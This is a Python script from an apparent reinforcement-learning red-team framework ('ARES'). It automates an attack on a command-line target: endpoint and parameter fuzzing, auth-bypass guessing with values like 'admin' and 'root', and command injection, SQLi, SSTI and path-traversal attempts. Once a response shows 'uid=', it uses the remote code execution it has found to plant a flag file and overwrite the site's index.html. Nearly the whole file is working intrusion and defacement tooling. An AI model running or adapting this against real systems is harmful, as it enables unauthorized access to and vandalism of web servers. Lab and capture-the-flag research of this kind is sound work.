#!/usr/bin/env python3
"""ARES Specialist Attack — No Hints Mode
Run: python3 scripts/specialist_attack.py <target> [cycles]

Pure exploration — specialists discover endpoints, params, and bypasses
through wordlist fuzzing. No hardcoded attack paths.
"""

import asyncio
import sys
import os
import time
import json
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
# Force unbuffered output
sys.stdout.reconfigure(line_buffering=True)

from agents.red_team.meta_coordinator import MetaCoordinator
from agents.red_team.specialist_base import AttackContext
from tools.red.web_exploit import _http_request
from engine.exploit_evolution import score_response
from engine.seed_controller import SeedController
from pathlib import Path

MODEL_PATH = Path('data/models/specialist_qtables.json')

# Generic wordlists — no target-specific knowledge
ENDPOINTS = [
    '/', '/admin', '/admin/', '/login', '/api', '/api/info',
    '/cgi-bin/', '/cgi-bin/test', '/cgi-bin/status', '/cgi-bin/admin',
    '/cgi-bin/admin_panel', '/cgi-bin/health', '/cgi-bin/nettools',
    '/cgi-bin/debug', '/cgi-bin/.debug', '/cgi-bin/.mgmt',
    '/.backup/', '/.env', '/robots.txt', '/flag.txt',
    '/uploads/', '/.htaccess', '/server-status',
]

PARAMS = [
    'id', 'cmd', 'exec', 'command', 'q', 'search', 'file', 'path',
    'page', 'action', 'do', 'func', 'module', 'name', 'input',
    'data', 'target', 'host', 'url', 'c', 'auth', 'token', 'key',
    'user', 'role', 'admin', 'debug', 'test', 'check', 'run', 'op',
]

AUTH_VALUES = [
    'admin', 'true', '1', 'yes', 'granted', 'root', 'bypass',
    'administrator', 'guest', 'test', 'debug', 'internal',
]


def log(step, elapsed, msg, color='0'):
    print(f'  \033[{color}m[{step:3d}] {elapsed:6.1f}s | {msg}\033[0m', flush=True)


def save_models(meta):
    data = {'meta_q_table': meta.q_table, 'specialists': {}}
    for sid, spec in meta.specialists.items():
        data['specialists'][sid] = {
            'q_table': spec.q_table, 'epsilon': spec.epsilon,
            'success_history': spec.success_history[-100:],
        }
    MODEL_PATH.parent.mkdir(parents=True, exist_ok=True)
    with open(MODEL_PATH, 'w') as f:
        json.dump(data, f, indent=2)


def load_models(meta):
    if not MODEL_PATH.exists():
        return False
    try:
        with open(MODEL_PATH) as f:
            data = json.load(f)
        meta.q_table = data.get('meta_q_table', {})
        for sid, sd in data.get('specialists', {}).items():
            if sid in meta.specialists:
                meta.specialists[sid].q_table = sd.get('q_table', {})
                meta.specialists[sid].epsilon = sd.get('epsilon', 0.3)
        return True
    except:
        return False


async def plant_flag(exec_fn, cycle, specialist, technique):
    """Plant CURRAHEE flag and replace website."""
    await exec_fn('echo "CURRAHEE - 3 MILES UP 3 MILES DOWN" > /var/www/html/flag.txt')
    await exec_fn(f'echo "Captured by ARES Specialist v3.0" >> /var/www/html/flag.txt')
    await exec_fn(f'echo "Specialist: {specialist} | Technique: {technique}" >> /var/www/html/flag.txt')
    await exec_fn('date >> /var/www/html/flag.txt')

    html = (
        '<html><head><title>CAPTURED</title></head>'
        '<body style="background:#0a0e17;color:#2dff6e;font-family:monospace;'
        'text-align:center;padding:60px">'
        '<h1 style="font-size:48px;text-shadow:0 0 20px #2dff6e">CAPTURED</h1>'
        '<h2 style="color:#3e9fff">ARES SPECIALIST ARCHITECTURE v3.0</h2>'
        '<div style="background:#131d33;padding:20px;border-radius:10px;'
        'display:inline-block;margin:20px;border:1px solid #1e2d4a">'
        f'<p>Cycle: {cycle}</p>'
        f'<p>Specialist: {specialist}</p>'
        f'<p>Technique: {technique}</p>'
        '</div>'
        '<h3 style="color:#ff3e3e;margin-top:30px">'
        '3 MILES UP - 3 MILES DOWN - CURRAHEE</h3>'
        '</body></html>'
    )
    await exec_fn(f"cat > /var/www/html/index.html << 'HTMLEOF'\n{html}\nHTMLEOF")

    # Verify
    s, b, _ = await _http_request(exec_fn.__self_target__ if hasattr(exec_fn, '__self_target__') else '', 80, '/flag.txt', timeout=5)
    return 'CURRAHEE' in b


async def run_cycle(target, port, meta, cycle_num):
    """One full attack cycle — pure exploration, no hints."""
    start = time.time()
    step = [0]

    def s(msg, color='90'):
        step[0] += 1
        log(step[0], time.time() - start, msg, color)

    # ── PHASE 1: Endpoint Discovery ──
    s('Scanning endpoints...', '96')
    live = {}
    for path in ENDPOINTS:
        try:
            st, body, hdr = await _http_request(target, port, path, timeout=3)
            if st == 200 and len(body) > 10:
                live[path] = body[:500]
                s(f'  [{st}] {path} ({len(body)} bytes)', '92')
        except:
            pass

    if not live:
        s('No live endpoints found', '91')
        return None

    # ── PHASE 2: Parameter Fuzzing ──
    s(f'Fuzzing params on {len(live)} endpoints...', '96')
    injectable = {}
    for ep, baseline in live.items():
        if ep in ('/', '/flag.txt', '/robots.txt'):
            continue
        for param in PARAMS:
            try:
                st, body, _ = await _http_request(target, port, f'{ep}?{param}=test123', timeout=3)
                if st == 200 and body != baseline and len(body) > 10:
                    injectable.setdefault(ep, []).append(param)
            except:
                pass
        if ep in injectable:
            s(f'  {ep} accepts: {injectable[ep]}', '93')

    # ── PHASE 3: Auth Bypass ──
    s('Probing auth bypasses...', '96')
    authed = {}
    for ep, params in injectable.items():
        for param in params:
            if param not in ('auth', 'token', 'key', 'role', 'admin', 'debug'):
                continue
            for val in AUTH_VALUES:
                try:
                    st, body, _ = await _http_request(target, port, f'{ep}?{param}={val}', timeout=3)
                    baseline = live.get(ep, '')
                    if st == 200 and 'unauthorized' not in body.lower() and len(body) > len(baseline):
                        authed[ep] = (param, val)
                        s(f'  BYPASS: {ep}?{param}={val}', '92')

                        # Train auth specialist
                        auth = meta.specialists['auth']
                        ctx = AttackContext(target=target, params=params)
                        st_key = auth.get_specialist_state_key(ctx)
                        auth.update_q_value(st_key, 'forced_browsing', 8.0, st_key)
                        auth.success_history.append(True)
                        break
                except:
                    pass
            if ep in authed:
                break

    # ── PHASE 4: Command Injection ──
    s('Testing command injection...', '96')
    cmdi = meta.specialists['cmdi']
    ctx = AttackContext(target=target, port=port, params=list(set(
        p for ps in injectable.values() for p in ps
    )))

    # Helper to build exec_fn for a discovered RCE
    def make_exec(ep, param, auth_str=''):
        async def fn(cmd):
            enc = urllib.parse.quote(cmd)
            prefix = f'{auth_str}&' if auth_str else ''
            await _http_request(target, port, f'{ep}?{prefix}{param}={enc}', timeout=5)
        fn.__self_target__ = target
        return fn

    # 4a: Direct injection on raw endpoints
    for ep, params in injectable.items():
        for param in params:
            for technique in cmdi.AVAILABLE_ACTIONS:
                payload = cmdi.TECHNIQUE_TO_PAYLOAD.get(technique, '')
                if not payload:
                    continue
                try:
                    enc = urllib.parse.quote(payload)
                    st, body, _ = await _http_request(target, port, f'{ep}?{param}={enc}', timeout=4)
                    rce = 'uid=' in body and 'gid=' in body

                    state = cmdi.get_specialist_state_key(ctx)
                    reward = 10.0 if rce else (-2.0 if 'BLOCKED' in body.upper() else score_response(st, body) * 5 - 1)
                    cmdi.update_q_value(state, technique, reward, state)

                    if rce:
                        cmdi.success_history.append(True)
                        s(f'RCE! {technique} on {ep}?{param}=', '91')
                        return {
                            'time': time.time() - start, 'specialist': 'cmdi',
                            'technique': technique, 'steps': step[0],
                            'chain': f'cmdi:{technique} on {ep}?{param}=',
                            'exec_fn': make_exec(ep, param),
                        }
                except:
                    pass

    # 4b: Injection behind auth bypass
    for ep, (aparam, aval) in authed.items():
        auth_str = f'{aparam}={aval}'
        for param in PARAMS:
            for technique in cmdi.AVAILABLE_ACTIONS:
                payload = cmdi.TECHNIQUE_TO_PAYLOAD.get(technique, '')
                if not payload:
                    continue
                try:
                    enc = urllib.parse.quote(payload)
                    url = f'{ep}?{auth_str}&{param}={enc}'
                    st, body, _ = await _http_request(target, port, url, timeout=4)
                    rce = 'uid=' in body and 'gid=' in body

                    state = cmdi.get_specialist_state_key(ctx)
                    reward = 10.0 if rce else score_response(st, body) * 5 - 1
                    cmdi.update_q_value(state, technique, reward, state)

                    if rce:
                        cmdi.success_history.append(True)
                        s(f'RCE! auth:{aparam}={aval} -> {technique} ({param})', '91')
                        return {
                            'time': time.time() - start, 'specialist': f'auth+cmdi',
                            'technique': technique, 'steps': step[0],
                            'chain': f'auth:{aparam}={aval} -> cmdi:{technique} ({param})',
                            'exec_fn': make_exec(ep, param, auth_str),
                        }
                except:
                    pass

    # ── PHASE 5: Other specialists ──
    s('Trying SQLi / SSTI / Path traversal...', '96')
    for sid in ['sqli', 'ssti', 'path']:
        spec = meta.specialists[sid]
        for ep, params in injectable.items():
            for param in params[:3]:
                for technique in spec.AVAILABLE_ACTIONS[:5]:
                    payload = getattr(spec, 'TECHNIQUE_TO_PAYLOAD', {}).get(technique, '')
                    if not payload:
                        continue
                    try:
                        enc = urllib.parse.quote(payload)
                        st, body, _ = await _http_request(target, port, f'{ep}?{param}={enc}', timeout=3)
                        if 'uid=' in body and 'gid=' in body:
                            s(f'RCE via {sid}:{technique}!', '91')
                            return {
                                'time': time.time() - start, 'specialist': sid,
                                'technique': technique, 'steps': step[0],
                                'chain': f'{sid}:{technique} on {ep}?{param}=',
                                'exec_fn': make_exec(ep, param),
                            }
                    except:
                        pass

    s(f'No RCE found after {step[0]} steps', '91')
    return None


async def main():
    if len(sys.argv) < 2:
        print('Usage: python3 scripts/specialist_attack.py <target> [cycles]')
        sys.exit(1)

    target = sys.argv[1]
    cycles = int(sys.argv[2]) if len(sys.argv) > 2 else 1
    port = 80

    meta = MetaCoordinator()
    loaded = load_models(meta)

    print(flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    print(f'\033[91m  ARES SPECIALIST v3.0 — NO HINTS\033[0m', flush=True)
    print(f'\033[91m  Target: {target} | Cycles: {cycles}\033[0m', flush=True)
    if loaded:
        print(f'\033[90m  Loaded Q-tables from previous training\033[0m', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)

    results = []

    for cycle in range(1, cycles + 1):
        print(f'\n\033[96m  ══ CYCLE {cycle}/{cycles} {"═"*45}\033[0m', flush=True)
        SeedController.apply_seed(42 * 100000 + cycle)

        result = await run_cycle(target, port, meta, cycle)

        if result:
            results.append(result)
            print(f'\033[92m  ✓ CAPTURED in {result["time"]:.1f}s '
                  f'({result["steps"]} steps)\033[0m', flush=True)
            print(f'\033[92m  ✓ {result["chain"]}\033[0m', flush=True)

            # Plant flag
            flagged = await plant_flag(
                result['exec_fn'], cycle,
                result['specialist'], result['technique']
            )
            if flagged:
                print(f'\033[92m  ✓ FLAG PLANTED — http://{target}/\033[0m', flush=True)
            else:
                # Try verify directly
                s, b, _ = await _http_request(target, port, '/flag.txt', timeout=5)
                if 'CURRAHEE' in b:
                    print(f'\033[92m  ✓ FLAG PLANTED — http://{target}/\033[0m', flush=True)
                else:
                    print(f'\033[93m  ⚠ Flag write may have failed\033[0m', flush=True)

            # Reset between cycles
            if cycle < cycles:
                print(f'\033[90m  Resetting in 5s...\033[0m', flush=True)
                await asyncio.sleep(5)
                exec_fn = result['exec_fn']
                await exec_fn('echo "NO FLAG YET" > /var/www/html/flag.txt')
        else:
            results.append({'time': 0, 'specialist': '-', 'chain': '-'})
            print(f'\033[91m  ✗ FAILED\033[0m', flush=True)

        save_models(meta)

    # ── Summary ──
    wins = [r for r in results if 'exec_fn' in r]
    times = [r['time'] for r in wins]

    print(f'\n\033[91m{"="*65}\033[0m', flush=True)
    print(f'  Captures: {len(wins)}/{cycles} '
          f'({len(wins)/max(1,cycles)*100:.0f}%)', flush=True)
    if times:
        print(f'  Avg: {sum(times)/len(times):.1f}s | '
              f'Best: {min(times):.1f}s | Worst: {max(times):.1f}s', flush=True)
    chains = {}
    for r in wins:
        c = r.get('chain', '')
        chains[c] = chains.get(c, 0) + 1
    for c, n in sorted(chains.items(), key=lambda x: -x[1]):
        print(f'  [{n}x] {c}', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)


if __name__ == '__main__':
    asyncio.run(main())
